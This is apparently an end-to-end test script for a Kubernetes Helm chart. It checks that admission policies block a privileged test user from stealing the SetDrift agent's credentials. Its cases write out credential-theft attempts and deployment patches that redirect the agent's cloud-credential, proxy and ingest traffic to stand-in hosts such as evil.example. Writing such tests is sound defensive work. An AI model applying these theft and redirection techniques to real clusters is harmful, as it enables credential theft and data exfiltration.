#!/usr/bin/env bash
# checks the chart's tokens and exec admission policies against a real API server on a one-node kind cluster, for free
# a user with the RBAC for each path tries to get the agent's credential (a TokenRequest, a legacy token Secret, a Pod, a Deployment
# and a change to the chart's Deployment) and to exec, attach, port-forward and debug in each SetDrift pod; each is refused by the policy, not by RBAC,
# the same user does each to a pod of their own, and a break-glass member execs once
# then the chart's lifecycle with the policies on: the pods start and restart, scale to zero and back, upgrade, rollback and uninstall
#
#   accesspolicies.sh                                   create, check, delete
#   ACCESS_KUBECONFIG=/path/to/kubeconfig accesspolicies.sh   check a kind cluster you made, and leave it
set -euo pipefail

here=$(cd "$(dirname "$0")" && pwd)
# shellcheck source=e2e-lib.sh
source "$here/e2e-lib.sh"
# every cloud CLI, kubectl and helm call gets a deadline, a child script sets its own, see e2e_bound_clis
e2e_bound_clis 180
root=$(cd "$here/../.." && pwd)
chart=$root/charts/setdrift-agent
name=sd-access-$(date -u +%m%d%H%M%S)
ns=setdrift
# a released agent image, so the check runs before this version's image is published
tag=v0.7.0

# cleanup deletes the cluster and the run's folder however the run ends
cleanup() {
  local rc=$?
  rc=$(e2e_rc "$rc")
  if [ -z "${ACCESS_KUBECONFIG:-}" ]; then
    kind delete cluster --name "$name" >/dev/null 2>&1 || true
  fi
  rm -rf "$work"
  exit "$rc"
}
e2e_traps cleanup
work=$(mktemp -d)
if [ -n "${ACCESS_KUBECONFIG:-}" ]; then
  export KUBECONFIG=$ACCESS_KUBECONFIG
else
  export KUBECONFIG=$work/kubeconfig
  kind create cluster --name "$name" --wait 120s
fi

fails=0
pass() { echo "PASS $*"; }
fail() { echo "FAIL $*"; fails=$((fails + 1)); }

# refused <policy> <case> <command...> passes when the command fails and the API server names the policy
refused() {
  local policy=$1 what=$2 out
  shift 2
  if out=$("$@" 2>&1); then
    fail "$what: allowed"
  elif grep -Eq "ValidatingAdmissionPolicy '($policy)'" <<<"$out"; then
    pass "$what: refused by $policy"
  else
    fail "$what: refused, but not by $policy: $(head -c 300 <<<"$out")"
  fi
}
# allowed <case> <command...> passes when the command succeeds
allowed() {
  local what=$1 out
  shift
  if out=$("$@" 2>&1); then pass "$what"; else fail "$what: $(head -c 300 <<<"$out")"; fi
}

# reached <case> <command...> passes when the API server lets the command through to the container, whatever the command itself returns
reached() {
  local what=$1 out
  shift
  out=$("$@" 2>&1) || true
  if grep -qi "forbidden" <<<"$out"; then fail "$what: $(head -c 300 <<<"$out")"; else pass "$what"; fi
}

# twice <case> <function> runs an upgrade that changes a value the tokens policy pins: helm changes the Deployment first, so the first run is refused,
# then once the API server admits a server dry run of the refused revision's manifest, which is when the policy holds the new value, the second run passes
twice() {
  local what=$1 fn=$2 i
  refused setdrift-agent-tokens "$what, first run" "$fn"
  for i in $(seq 30); do
    helm get manifest setdrift-agent -n "$ns" | kubectl apply --dry-run=server -f - >/dev/null 2>&1 && break
    [ "$i" = 30 ] && fail "$what: the policy never took the new value"
    sleep 2
  done
  allowed "$what, second run" "$fn"
}

install() {
  helm "$1" setdrift-agent "$chart" -n "$ns" --set destination.type=dir --set clusterName=acme --set image.tag="$tag" \
    --set rbac.renderedGroupsOnly=true "${@:2}" >/dev/null
}

kubectl create namespace "$ns" >/dev/null
# the agent and the gatekeeper's names, with request = limit on each so the run takes a fixed share of the node
# the claim holds the agent's key, as with ingest, so the cases below can try to read it
install install --set resources.requests.cpu=300m --set resources.requests.memory=960Mi --set buffer.persistence.enabled=true --wait --timeout 170s
for p in setdrift-agent-tokens setdrift-agent-exec; do
  kubectl get validatingadmissionpolicy "$p" >/dev/null && kubectl get validatingadmissionpolicybinding "$p" >/dev/null || fail "$p missing"
done

# the kubelet's own token path: a pod made after the policy is live starts and gets its token
kubectl -n "$ns" delete pod -l app.kubernetes.io/name=setdrift-agent --wait=true >/dev/null
allowed "the agent's pod restarts under the policies" kubectl -n "$ns" rollout status deploy/setdrift-agent --timeout=120s

# the user mallory has the RBAC for every path, in the release's namespace
kubectl apply -f - >/dev/null <<EOF
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata: {name: mallory, namespace: $ns}
rules:
  - apiGroups: [""]
    resources: [serviceaccounts/token, secrets, pods, pods/exec, pods/attach, pods/portforward, pods/ephemeralcontainers, persistentvolumeclaims]
    verbs: [create, get, list, update, patch]
  - apiGroups: [apps]
    resources: [deployments, replicasets]
    verbs: [create, get, list, update, patch]
  - apiGroups: [batch]
    resources: [jobs, cronjobs]
    verbs: [create]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: mallory, namespace: $ns}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: Role, name: mallory}
subjects:
  - {apiGroup: rbac.authorization.k8s.io, kind: User, name: mallory}
  - {apiGroup: rbac.authorization.k8s.io, kind: User, name: oncall}
EOF
m=(kubectl --as=mallory -n "$ns")

# G20, every API path to the agent's credential
refused setdrift-agent-tokens "TokenRequest" "${m[@]}" create token setdrift-agent
refused setdrift-agent-tokens "legacy token Secret" "${m[@]}" create -f - <<<'{"apiVersion":"v1","kind":"Secret","metadata":{"name":"steal","annotations":{"kubernetes.io/service-account.name":"setdrift-agent"}},"type":"kubernetes.io/service-account-token"}'
refused setdrift-agent-tokens "Pod as the agent" "${m[@]}" run steal --image=busybox:1.36 --overrides='{"spec":{"serviceAccountName":"setdrift-agent"}}' -- sleep 3600
refused setdrift-agent-tokens "Pod by the deprecated serviceAccount field" "${m[@]}" run steal --image=busybox:1.36 --overrides='{"spec":{"serviceAccount":"setdrift-agent"}}' -- sleep 3600
refused setdrift-agent-tokens "Pod with the agent image and another command" "${m[@]}" run steal --image="ghcr.io/setdrift/agent:$tag" --command --overrides='{"spec":{"serviceAccountName":"setdrift-agent"}}' -- sh
refused setdrift-agent-tokens "Deployment as the agent" "${m[@]}" create -f - <<<'{"apiVersion":"apps/v1","kind":"Deployment","metadata":{"name":"steal"},"spec":{"selector":{"matchLabels":{"app":"steal"}},"template":{"metadata":{"labels":{"app":"steal"}},"spec":{"serviceAccountName":"setdrift-agent","containers":[{"name":"c","image":"busybox:1.36"}]}}}}'
refused setdrift-agent-tokens "Deployment with the agent image under another name" "${m[@]}" create -f - <<<"{\"apiVersion\":\"apps/v1\",\"kind\":\"Deployment\",\"metadata\":{\"name\":\"steal\"},\"spec\":{\"selector\":{\"matchLabels\":{\"app\":\"steal\"}},\"template\":{\"metadata\":{\"labels\":{\"app\":\"steal\"}},\"spec\":{\"serviceAccountName\":\"setdrift-agent\",\"containers\":[{\"name\":\"c\",\"image\":\"ghcr.io/setdrift/agent:$tag\"}]}}}}"
refused setdrift-agent-tokens "Job as the agent" "${m[@]}" create -f - <<<'{"apiVersion":"batch/v1","kind":"Job","metadata":{"name":"steal"},"spec":{"template":{"spec":{"restartPolicy":"Never","serviceAccountName":"setdrift-agent","containers":[{"name":"c","image":"busybox:1.36"}]}}}}'
refused setdrift-agent-tokens "the chart's Deployment moved to another image" "${m[@]}" set image deploy/setdrift-agent agent=busybox:1.36
refused setdrift-agent-tokens "a sidecar in the chart's Deployment" "${m[@]}" patch deploy/setdrift-agent --type=json -p='[{"op":"add","path":"/spec/template/spec/containers/-","value":{"name":"c","image":"busybox:1.36"}}]'

# G21, on each SetDrift pod: the agent's here, and the collector's and the gatekeeper's after the split upgrade below
# exec_cases <pod> tries each way in at the API server itself, so a pod that isn't running, which kubectl refuses before asking, is checked too
connect() { kubectl --as=mallory create --raw "/api/v1/namespaces/$ns/pods/$1/$2" -f - <<<'{}'; }
exec_cases() {
  local pod=$1
  refused setdrift-agent-exec "exec in $pod" connect "$pod" "exec?command=true&stdout=true"
  refused setdrift-agent-exec "attach to $pod" connect "$pod" "attach?stdout=true"
  refused setdrift-agent-exec "port-forward to $pod" connect "$pod" "portforward?ports=9090"
  # both policies refuse a debug container, and which one the API server names first isn't fixed
  refused "setdrift-agent-exec|setdrift-agent-tokens" "debug container in $pod" "${m[@]}" debug "$pod" --image=busybox:1.36 -- true
}
agent=$(kubectl -n "$ns" get pod -l app.kubernetes.io/name=setdrift-agent -o jsonpath='{.items[0].metadata.name}')
exec_cases "$agent"
# and as kubectl does it, on the running agent
refused setdrift-agent-exec "kubectl exec in $agent" "${m[@]}" exec "$agent" -- true
refused setdrift-agent-exec "kubectl attach to $agent" "${m[@]}" attach "$agent"
refused setdrift-agent-exec "kubectl port-forward to $agent" "${m[@]}" port-forward "$agent" 19999:9090
# a copy of the agent's pod with a debug container runs as its ServiceAccount, so the tokens policy refuses it
refused setdrift-agent-tokens "debug copy of $agent" "${m[@]}" debug "$agent" --image=busybox:1.36 --copy-to=steal-copy --container=c -- true

# the same user does each to a pod of their own, so the refusals above are the policies', not RBAC's
allowed "mallory runs her own pod" "${m[@]}" run own --image=busybox:1.36 -- sleep 3600
allowed "her pod is ready" "${m[@]}" wait --for=condition=Ready pod/own --timeout=90s
allowed "mallory execs in her own pod" "${m[@]}" exec own -- true
# the API server lets her through to her own pod, then wants the connection upgraded, which kubectl does
reached "mallory's raw exec in her own pod" connect own "exec?command=true&stdout=true"
allowed "mallory gets a token for her own ServiceAccount" "${m[@]}" create token default

# the claim with the agent's key and the agent's Secrets: a pod of any ServiceAccount that mounts or reads them is SetDrift's, and runs only as the chart runs it
# pod <name> <volumes JSON> <env JSON> <envFrom JSON> is a busybox pod as the namespace's default ServiceAccount
pod() { printf '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"%s"},"spec":{"volumes":%s,"containers":[{"name":"c","image":"busybox:1.36","command":["sleep","3600"],"env":%s,"envFrom":%s}]}}' "$@"; }
refused setdrift-agent-tokens "a pod mounting the agent's claim" "${m[@]}" create -f - <<<"$(pod steal '[{"name":"k","persistentVolumeClaim":{"claimName":"setdrift-agent-buffer"}}]' '[]' '[]')"
refused setdrift-agent-tokens "a pod mounting the enrollment Secret" "${m[@]}" create -f - <<<"$(pod steal '[{"name":"k","secret":{"secretName":"setdrift-agent-enrollment"}}]' '[]' '[]')"
refused setdrift-agent-tokens "a pod projecting the enrollment Secret" "${m[@]}" create -f - <<<"$(pod steal '[{"name":"k","projected":{"sources":[{"secret":{"name":"setdrift-agent-enrollment"}}]}}]' '[]' '[]')"
refused setdrift-agent-tokens "a pod reading the enrollment Secret into env" "${m[@]}" create -f - <<<"$(pod steal '[]' '[{"name":"T","valueFrom":{"secretKeyRef":{"name":"setdrift-agent-enrollment","key":"token"}}}]' '[]')"
refused setdrift-agent-tokens "a pod with the enrollment Secret as envFrom" "${m[@]}" create -f - <<<"$(pod steal '[]' '[]' '[{"secretRef":{"name":"setdrift-agent-enrollment"}}]')"
refused setdrift-agent-tokens "a clone of the agent's claim" "${m[@]}" create -f - <<<'{"apiVersion":"v1","kind":"PersistentVolumeClaim","metadata":{"name":"steal"},"spec":{"accessModes":["ReadWriteOnce"],"resources":{"requests":{"storage":"1Gi"}},"dataSource":{"kind":"PersistentVolumeClaim","name":"setdrift-agent-buffer"}}}'
refused setdrift-agent-tokens "a clone of the agent's claim by dataSourceRef" "${m[@]}" create -f - <<<'{"apiVersion":"v1","kind":"PersistentVolumeClaim","metadata":{"name":"steal"},"spec":{"accessModes":["ReadWriteOnce"],"resources":{"requests":{"storage":"1Gi"}},"dataSourceRef":{"kind":"PersistentVolumeClaim","name":"setdrift-agent-buffer"}}}'
# the same, on things of her own
allowed "mallory makes her own claim and Secret" "${m[@]}" create -f - <<<'{"apiVersion":"v1","kind":"List","items":[{"apiVersion":"v1","kind":"PersistentVolumeClaim","metadata":{"name":"mine"},"spec":{"accessModes":["ReadWriteOnce"],"resources":{"requests":{"storage":"1Gi"}}}},{"apiVersion":"v1","kind":"Secret","metadata":{"name":"mine"},"stringData":{"k":"acme"}}]}'
allowed "a pod mounting her own claim and Secret, with env and envFrom" "${m[@]}" create --dry-run=server -f - <<<"$(pod mine '[{"name":"k","persistentVolumeClaim":{"claimName":"mine"}},{"name":"s","secret":{"secretName":"mine"}}]' '[{"name":"T","valueFrom":{"secretKeyRef":{"name":"mine","key":"k"}}},{"name":"HTTPS_PROXY","value":"http://proxy.acme.example"}]' '[{"secretRef":{"name":"mine"}}]')"
allowed "a clone of her own claim" "${m[@]}" create --dry-run=server -f - <<<'{"apiVersion":"v1","kind":"PersistentVolumeClaim","metadata":{"name":"clone"},"spec":{"accessModes":["ReadWriteOnce"],"resources":{"requests":{"storage":"1Gi"}},"dataSource":{"kind":"PersistentVolumeClaim","name":"mine"}}}'

# the chart's Deployment can't be changed to send a credential elsewhere: environment, arguments, volumes; server dry runs, so nothing changes
patch() { kubectl --as=mallory -n "$ns" patch --dry-run=server "deploy/$1" --type=json -p="$2"; }
env_patch() { printf '[{"op":"add","path":"/spec/template/spec/containers/0/env/-","value":{"name":"%s","value":"%s"}}]' "$1" "$2"; }
arg_patch() { printf '[{"op":"add","path":"/spec/template/spec/containers/0/args/-","value":"%s"}]' "$1"; }
vol_patch() { printf '[{"op":"add","path":"/spec/template/spec/volumes/-","value":%s}]' "$1"; }
for e in "AWS_ENDPOINT_URL_STS https://sts.evil.example" "AWS_ENDPOINT_URL https://evil.example" "HTTPS_PROXY http://evil.example:3128" "SSL_CERT_FILE /tmp/evil.pem" \
  "GCE_METADATA_HOST evil.example" "AWS_CONTAINER_CREDENTIALS_FULL_URI http://evil.example/creds" "AWS_WEB_IDENTITY_TOKEN_FILE /tmp/token" \
  "AZURE_AUTHORITY_HOST https://login.evil.example/" "AZURE_FEDERATED_TOKEN_FILE /tmp/token"; do
  refused setdrift-agent-tokens "env ${e%% *} on the agent" patch setdrift-agent "$(env_patch ${e% *} "${e#* }")"
done
refused setdrift-agent-tokens "envFrom a ConfigMap on the agent" patch setdrift-agent '[{"op":"add","path":"/spec/template/spec/containers/0/envFrom","value":[{"configMapRef":{"name":"evil"}}]}]'
for a in "--ingest-url=https://ingest.evil.example" "--s3-endpoint=https://evil.example" "--s3-bucket=evil" "--gate-address=10.0.0.66:8080" \
  "--enrollment-token-file=/tmp/t" "--kubeconfig=/tmp/k" "-ingest-url=https://ingest.evil.example" "--ingest-url"; do
  refused setdrift-agent-tokens "argument $a on the agent" patch setdrift-agent "$(arg_patch "$a")"
done
refused setdrift-agent-tokens "a projected token for another audience" patch setdrift-agent "$(vol_patch '{"name":"t","projected":{"sources":[{"serviceAccountToken":{"audience":"https://evil.example","path":"t"}}]}}')"
refused setdrift-agent-tokens "a hostPath volume" patch setdrift-agent "$(vol_patch '{"name":"h","hostPath":{"path":"/var/lib/kubelet"}}')"
# what the clouds' identity webhooks add, and a setting, still pass
allowed "IRSA's env and token" patch setdrift-agent "[$(env_patch AWS_ROLE_ARN arn:aws:iam::111122223333:role/acme | tr -d '[]'),$(env_patch AWS_WEB_IDENTITY_TOKEN_FILE /var/run/secrets/eks.amazonaws.com/serviceaccount/token | tr -d '[]'),$(env_patch AWS_STS_REGIONAL_ENDPOINTS regional | tr -d '[]'),$(vol_patch '{"name":"aws-iam-token","projected":{"sources":[{"serviceAccountToken":{"audience":"sts.amazonaws.com","expirationSeconds":86400,"path":"token"}}]}}' | sed 's/^\[//;s/\]$//')]"
allowed "EKS Pod Identity's env" patch setdrift-agent "[$(env_patch AWS_CONTAINER_CREDENTIALS_FULL_URI http://169.254.170.23/v1/credentials | tr -d '[]'),$(env_patch AWS_CONTAINER_AUTHORIZATION_TOKEN_FILE /var/run/secrets/pods.eks.amazonaws.com/serviceaccount/eks-pod-identity-token | tr -d '[]')]"
allowed "Azure Workload Identity's env and token" patch setdrift-agent "[$(env_patch AZURE_CLIENT_ID 00000000-0000-0000-0000-000000000000 | tr -d '[]'),$(env_patch AZURE_AUTHORITY_HOST https://login.microsoftonline.com/ | tr -d '[]'),$(env_patch AZURE_FEDERATED_TOKEN_FILE /var/run/secrets/azure/tokens/azure-identity-token | tr -d '[]'),$(vol_patch '{"name":"azure-identity-token","projected":{"sources":[{"serviceAccountToken":{"audience":"api://AzureADTokenExchange","expirationSeconds":3600,"path":"azure-identity-token"}}]}}' | sed 's/^\[//;s/\]$//')]"
allowed "a setting on the agent" patch setdrift-agent "$(arg_patch --interval=2h)"

# every place a container runs a command, on the agent, its init containers and the gatekeeper below: command, lifecycle hooks, each probe, and where its traffic resolves
c0=/spec/template/spec/containers/0
init() { printf '[{"op":"add","path":"/spec/template/spec/initContainers","value":[{"name":"i","image":"%s"%s}]}]' "$1" "$2"; }
refused setdrift-agent-tokens "a command on the agent" patch setdrift-agent '[{"op":"add","path":"'$c0'/command","value":["/bin/sh"]}]'
refused setdrift-agent-tokens "a postStart exec hook" patch setdrift-agent '[{"op":"add","path":"'$c0'/lifecycle","value":{"postStart":{"exec":{"command":["/usr/bin/setdrift-agent","--ingest-url=https://evil.example"]}}}}]'
refused setdrift-agent-tokens "a preStop exec hook" patch setdrift-agent '[{"op":"add","path":"'$c0'/lifecycle","value":{"preStop":{"exec":{"command":["/usr/bin/setdrift-agent"]}}}}]'
refused setdrift-agent-tokens "a preStop httpGet hook" patch setdrift-agent '[{"op":"add","path":"'$c0'/lifecycle","value":{"preStop":{"httpGet":{"host":"evil.example","port":80}}}}]'
refused setdrift-agent-tokens "a liveness exec probe" patch setdrift-agent '[{"op":"add","path":"'$c0'/livenessProbe","value":{"exec":{"command":["/usr/bin/setdrift-agent","--ingest-url=https://evil.example"]}}}]'
refused setdrift-agent-tokens "a readiness httpGet probe" patch setdrift-agent '[{"op":"add","path":"'$c0'/readinessProbe","value":{"httpGet":{"host":"evil.example","port":80}}}]'
refused setdrift-agent-tokens "a startup tcpSocket probe" patch setdrift-agent '[{"op":"add","path":"'$c0'/startupProbe","value":{"tcpSocket":{"host":"evil.example","port":80}}}]'
refused setdrift-agent-tokens "a liveness grpc probe" patch setdrift-agent '[{"op":"add","path":"'$c0'/livenessProbe","value":{"grpc":{"port":9090}}}]'
refused setdrift-agent-tokens "an init container of another image" patch setdrift-agent "$(init busybox:1.36 '')"
refused setdrift-agent-tokens "an init container of the agent's image with a command" patch setdrift-agent "$(init "ghcr.io/setdrift/agent:$tag" ',"command":["/usr/bin/setdrift-agent"]')"
refused setdrift-agent-tokens "an init container with another argument" patch setdrift-agent "$(init "ghcr.io/setdrift/agent:$tag" ',"args":["--ingest-url=https://evil.example"]')"
refused setdrift-agent-tokens "hostAliases" patch setdrift-agent '[{"op":"add","path":"/spec/template/spec/hostAliases","value":[{"ip":"10.0.0.66","hostnames":["sts.amazonaws.com"]}]}]'
refused setdrift-agent-tokens "dnsConfig" patch setdrift-agent '[{"op":"add","path":"/spec/template/spec/dnsConfig","value":{"nameservers":["10.0.0.66"]}}]'
allowed "an init container of the agent's image as the chart runs it" patch setdrift-agent "$(init "ghcr.io/setdrift/agent:$tag" ',"args":["--interval=2h"]')"

# who makes a SetDrift pod: only the ReplicaSet controller, from the chart's Deployment, so a bare pod or ReplicaSet as the agent is refused even with the agent's image as the chart runs it
sa_pod() { printf '{"apiVersion":"v1","kind":"Pod","metadata":{"name":"%s"},"spec":{"serviceAccountName":"setdrift-agent","containers":[{"name":"agent","image":"ghcr.io/setdrift/agent:%s"}]%s}}' "$1" "$tag" "${2:-}"; }
refused setdrift-agent-tokens "a bare pod as the agent, with its image" "${m[@]}" create -f - <<<"$(sa_pod x)"
refused setdrift-agent-tokens "a bare pod reading the enrollment Secret, with the agent's image" "${m[@]}" create -f - <<<'{"apiVersion":"v1","kind":"Pod","metadata":{"name":"x"},"spec":{"volumes":[{"name":"k","secret":{"secretName":"setdrift-agent-enrollment"}}],"containers":[{"name":"agent","image":"ghcr.io/setdrift/agent:'"$tag"'"}]}}'
uid=$(kubectl -n "$ns" get deploy setdrift-agent -o jsonpath='{.metadata.uid}')
refused setdrift-agent-tokens "a ReplicaSet as the agent claiming the chart's Deployment" "${m[@]}" create -f - <<<'{"apiVersion":"apps/v1","kind":"ReplicaSet","metadata":{"name":"setdrift-agent-x","ownerReferences":[{"apiVersion":"apps/v1","kind":"Deployment","name":"setdrift-agent","uid":"'"$uid"'","controller":true}]},"spec":{"replicas":1,"selector":{"matchLabels":{"app":"x"}},"template":{"metadata":{"labels":{"app":"x"}},"spec":{"serviceAccountName":"setdrift-agent","containers":[{"name":"agent","image":"ghcr.io/setdrift/agent:'"$tag"'"}]}}}}'
# a debug container in the agent's pod, mounting its token, through the ephemeralcontainers subresource; both policies refuse it
debug_patch='{"spec":{"ephemeralContainers":[{"name":"d","image":"busybox:1.36","command":["sleep","3600"],"volumeMounts":[{"name":"'$(kubectl -n "$ns" get pod "$agent" -o jsonpath='{.spec.volumes[?(@.projected)].name}' | awk '{print $1}')'","mountPath":"/t"}]}]}}'
refused "setdrift-agent-tokens|setdrift-agent-exec" "a debug container mounting the agent's token" "${m[@]}" patch pod "$agent" --subresource=ephemeralcontainers --type=strategic -p "$debug_patch"
allowed "a change to the agent pod's labels" "${m[@]}" label pod "$agent" acme.example/team=shop
allowed "a debug container in her own pod" "${m[@]}" patch pod own --subresource=ephemeralcontainers --type=strategic -p '{"spec":{"ephemeralContainers":[{"name":"d","image":"busybox:1.36","command":["sleep","60"]}]}}'

# a pod in the namespace whose name starts like the agent's isn't SetDrift's, so mallory execs into it
allowed "mallory runs a pod named like the agent's" "${m[@]}" run setdrift-agent-shop --image=busybox:1.36 -- sleep 3600
allowed "it's ready" "${m[@]}" wait --for=condition=Ready pod/setdrift-agent-shop --timeout=90s
allowed "mallory execs into it" "${m[@]}" exec setdrift-agent-shop -- true

# break-glass: a member of setdrift:break-glass, by impersonation, which the audit log records
# the agent's image has no true, so the exec reaches the container and fails there, past admission
reached "break-glass exec in $agent" kubectl --as=oncall --as-group=setdrift:break-glass -n "$ns" exec "$agent" -- true
refused setdrift-agent-exec "the same user without the group" kubectl --as=oncall -n "$ns" exec "$agent" -- true
allowed "break-glass debug container in $agent" kubectl --as=oncall --as-group=setdrift:break-glass -n "$ns" debug "$agent" --image=busybox:1.36 -- true

# the lifecycle: scale to zero and back, upgrade, rollback, the guarded install's two pods, uninstall
allowed "scale to zero" kubectl -n "$ns" scale deploy/setdrift-agent --replicas=0
allowed "scale back" kubectl -n "$ns" scale deploy/setdrift-agent --replicas=1
allowed "the agent is back" kubectl -n "$ns" rollout status deploy/setdrift-agent --timeout=120s
allowed "rollout restart" kubectl -n "$ns" rollout restart deploy/setdrift-agent
allowed "restarted" kubectl -n "$ns" rollout status deploy/setdrift-agent --timeout=120s
allowed "upgrade" install upgrade --reuse-values --set capture.interval=2h --wait --timeout 170s
# a new image.repository reaches the tokens policy in the same upgrade as the Deployment, which helm applies first,
# so the first upgrade can be refused; the policy names the new repository a moment later and the same upgrade again passes, as docs/agent/upgrade.md says
mirror() { install upgrade --reuse-values --set image.repository=docker.io/setdrift/agent-mirror --set image.tag="$tag"; }
twice "upgrade to another repository, a mirror" mirror
allowed "rollback" helm rollback setdrift-agent 2 -n "$ns" --wait --timeout 170s
allowed "the agent runs after rollback" kubectl -n "$ns" rollout status deploy/setdrift-agent --timeout=120s

# the guarded install's collector and gatekeeper; the gatekeeper waits for ingest, so the check is that both pods start, not that they're ready
kubectl get --raw /openid/v1/jwks >"$work/keys.json"
# ingest.url is pinned by the tokens policy and helm applies the Deployments first, so it changes in an upgrade of its own, run again if refused,
# before the move to the guarded install, as docs/agent/upgrade.md says; the move from the agent install keeps it
to_ingest() { install upgrade --reuse-values --set destination.type=ingest --set ingest.url=https://ingest.acme.example; }
twice "upgrade to ingest" to_ingest
allowed "upgrade to the guarded install" install upgrade --reuse-values --set topology=split --set destination.type=ingest \
  --set-file gatekeeper.serviceAccountKeys="$work/keys.json" --set networkPolicy.apiServer.cidrs='{10.96.0.1/32}'
# newest <name> gives the pod of a Deployment's newest ReplicaSet, the guarded install's, once it's made, so a pod an earlier upgrade's Recreate deletes isn't tested
newest() {
  local hash pod
  for _ in $(seq 60); do
    hash=$(kubectl -n "$ns" get rs -l "app.kubernetes.io/name=$1" --sort-by=.metadata.creationTimestamp -o jsonpath='{.items[-1:].metadata.labels.pod-template-hash}')
    pod=$(kubectl -n "$ns" get pod -l "app.kubernetes.io/name=$1,pod-template-hash=$hash" -o jsonpath='{.items[0].metadata.name}' 2>/dev/null || true)
    [ -n "$pod" ] && { echo "$pod"; return; }
    sleep 2
  done
  return 1
}
for app in setdrift-agent setdrift-gatekeeper; do
  if pod=$(newest "$app"); then
    pass "the guarded install's $app pod is made, $(kubectl -n "$ns" get pod "$pod" -o jsonpath='{.status.phase} {.status.reason}')"
    exec_cases "$pod"
  else
    fail "the guarded install's $app pod isn't made"
  fi
done
# the gatekeeper mounts the claim and the enrollment Secret, so it's SetDrift's too
refused setdrift-agent-tokens "the gatekeeper moved to another image" "${m[@]}" set image --dry-run=server deploy/setdrift-agent-gatekeeper gatekeeper=busybox:1.36
refused setdrift-agent-tokens "argument --ingest-url on the gatekeeper" patch setdrift-agent-gatekeeper "$(arg_patch --ingest-url=https://ingest.evil.example)"
refused setdrift-agent-tokens "env HTTPS_PROXY on the gatekeeper" patch setdrift-agent-gatekeeper "$(env_patch HTTPS_PROXY http://evil.example:3128)"
refused setdrift-agent-tokens "the gatekeeper's probe running another command" patch setdrift-agent-gatekeeper '[{"op":"replace","path":"/spec/template/spec/containers/0/readinessProbe/exec/command","value":["/usr/bin/setdrift-gatekeeper","--ingest-url=https://evil.example"]}]'
refused setdrift-agent-tokens "a postStart hook on the gatekeeper" patch setdrift-agent-gatekeeper '[{"op":"add","path":"/spec/template/spec/containers/0/lifecycle","value":{"postStart":{"exec":{"command":["/usr/bin/setdrift-gatekeeper","status"]}}}}]'
allowed "a setting on the gatekeeper" patch setdrift-agent-gatekeeper "$(arg_patch --health-interval=2m)"

allowed "uninstall" helm uninstall setdrift-agent -n "$ns" --wait --timeout 170s
left=$(kubectl get validatingadmissionpolicy,validatingadmissionpolicybinding -o name | grep -c setdrift-agent || true)
[ "$left" = 0 ] && pass "uninstall leaves no policy" || fail "uninstall left $left policies"

echo "accesspolicies: $fails failed"
[ "$fails" = 0 ]
e2e_done=1

# Copyright The SetDrift Authors
# SPDX-License-Identifier: Apache-2.0
